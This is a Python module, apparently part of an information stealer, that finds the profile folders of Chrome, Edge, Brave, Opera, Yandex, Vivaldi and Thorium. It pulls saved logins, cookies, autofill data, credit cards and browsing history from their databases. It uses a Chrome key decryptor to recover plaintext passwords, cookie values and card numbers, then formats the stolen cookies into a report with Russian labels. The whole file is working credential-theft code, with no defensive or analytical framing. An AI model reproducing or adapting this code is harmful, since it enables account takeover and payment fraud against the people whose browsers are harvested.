# browser_chromium.py
import os
from config import LOCAL, APPDATA
from db_reader import read_table, db_exists
from chrome_decrypt import ChromeDecryptor

CHROMIUM_BROWSERS = {
    "Chrome":  os.path.join(LOCAL, "Google", "Chrome", "User Data"),
    "Edge":    os.path.join(LOCAL, "Microsoft", "Edge", "User Data"),
    "Brave":   os.path.join(LOCAL, "BraveSoftware", "Brave-Browser", "User Data"),
    "Opera":   os.path.join(APPDATA, "Opera Software", "Opera Stable"),
    "Yandex":  os.path.join(LOCAL, "Yandex", "YandexBrowser", "User Data"),
    "Vivaldi": os.path.join(LOCAL, "Vivaldi", "User Data"),
    "Thorium": os.path.join(LOCAL, "Thorium", "User Data"),
}

def _profiles(user_data):
    if not os.path.isdir(user_data):
        return []
    return [os.path.join(user_data, d) for d in os.listdir(user_data)
            if os.path.isdir(os.path.join(user_data, d))
            and os.path.exists(os.path.join(user_data, d, "Login Data"))]

def collect_browser(name, user_data):
    res = {"name": name, "profiles": []}
    if not os.path.isdir(user_data):
        return res
    ls = os.path.join(user_data, "Local State")
    dec = ChromeDecryptor(ls) if os.path.exists(ls) else None

    for prof in _profiles(user_data):
        p = {"path": prof, "logins": [], "cookies": [], "autofill": [], "history": [], "cards": []}
        ld = os.path.join(prof, "Login Data")
        if db_exists(ld):
            for url, user, pw in read_table(ld, "SELECT origin_url, username_value, password_value FROM logins"):
                p["logins"].append({"url": url, "user": user, "pass": dec.decrypt_str(pw) if dec else ""})
        ck = os.path.join(prof, "Network", "Cookies")
        if not os.path.exists(ck):
            ck = os.path.join(prof, "Cookies")
        if db_exists(ck):
            for host, name_, val, enc in read_table(ck, "SELECT host_key, name, value, encrypted_value FROM cookies"):
                p["cookies"].append({"host": host, "name": name_, "value": val or (dec.decrypt_str(enc) if dec else "")})
        af = os.path.join(prof, "Web Data")
        if db_exists(af):
            for name_, val in read_table(af, "SELECT name, value FROM autofill"):
                p["autofill"].append({"name": name_, "value": val})
            for cnum, exp, name_ in read_table(af, "SELECT card_number_encrypted, expiration_month, name_on_card FROM credit_cards"):
                p["cards"].append({"number": dec.decrypt_str(cnum) if dec else "", "exp": exp, "name": name_})
        hs = os.path.join(prof, "History")
        if db_exists(hs):
            for url, title, last in read_table(hs, "SELECT url, title, last_visit_time FROM urls ORDER BY last_visit_time DESC LIMIT 500"):
                p["history"].append({"url": url, "title": title, "ts": last})
        res["profiles"].append(p)
    return res

def collect_all_chromium():
    return [collect_browser(n, d) for n, d in CHROMIUM_BROWSERS.items() if os.path.isdir(d)]

def format_cookies_report(chromium_list: list) -> str:
    lines = []
    for b in chromium_list:
        total = sum(len(p.get("cookies", [])) for p in b.get("profiles", []))
        if total == 0:
            continue
        lines.append(f"Браузер {b['name']} — {total} куки в нём")
        for p in b.get("profiles", []):
            for c in p.get("cookies", [])[:50]:
                lines.append(f"  {c['host']} | {c['name']} = {c['value'][:80]}")
        lines.append("")
    return "\n".join(lines)
